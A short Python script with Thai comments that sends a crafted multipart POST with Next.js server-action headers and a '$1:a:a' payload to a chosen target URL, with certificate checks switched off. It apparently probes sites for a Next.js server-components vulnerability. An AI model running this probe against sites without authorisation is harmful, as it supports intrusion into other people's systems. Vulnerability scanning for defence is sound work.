import warnings
import sys
import os
from contextlib import redirect_stderr
from io import StringIO

# Suppress all warnings before importing anything
warnings.filterwarnings('ignore')
os.environ["PYTHONWARNINGS"] = "ignore"

# Temporarily redirect stderr during urllib3 import to suppress the warning
_stderr = sys.stderr
try:
    sys.stderr = StringIO()
    import requests
    import urllib3
finally:
    sys.stderr = _stderr

# Disable all SSL and urllib3 warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.NotOpenSSLWarning)

# 1. ระบุเป้าหมาย
target_url = "https://example.com"  # ใส่ URL เป้าหมาย
# target_url = "https://example.com"

# 2. กำหนด Headers ให้ตรงกับ Request
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36 Assetnote/1.0.0",
    "Next-Action": "x",
    "X-Nextjs-Request-Id": "b5dce965",
    "Next-Router-State-Tree": '%5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%2Ctrue%5D',
}

# 3. เตรียมข้อมูล Multipart
# name="1" -> {}
# name="0" -> ["$1:a:a"]
files = {
    '1': (None, '{}'),
    '0': (None, '["$1:a:a"]')
}

try:
    # ส่ง Request (verify=False เพื่อข้าม SSL certificate verification)
    response = requests.post(target_url, headers=headers, files=files, verify=False)

    print(f"Status Code: {response.status_code}")
    print("Response Headers:")
    print(response.headers)
    print("\nResponse Body Preview:")
    print(response.text[:500])

except Exception as e:
    print(f"Error: {e}")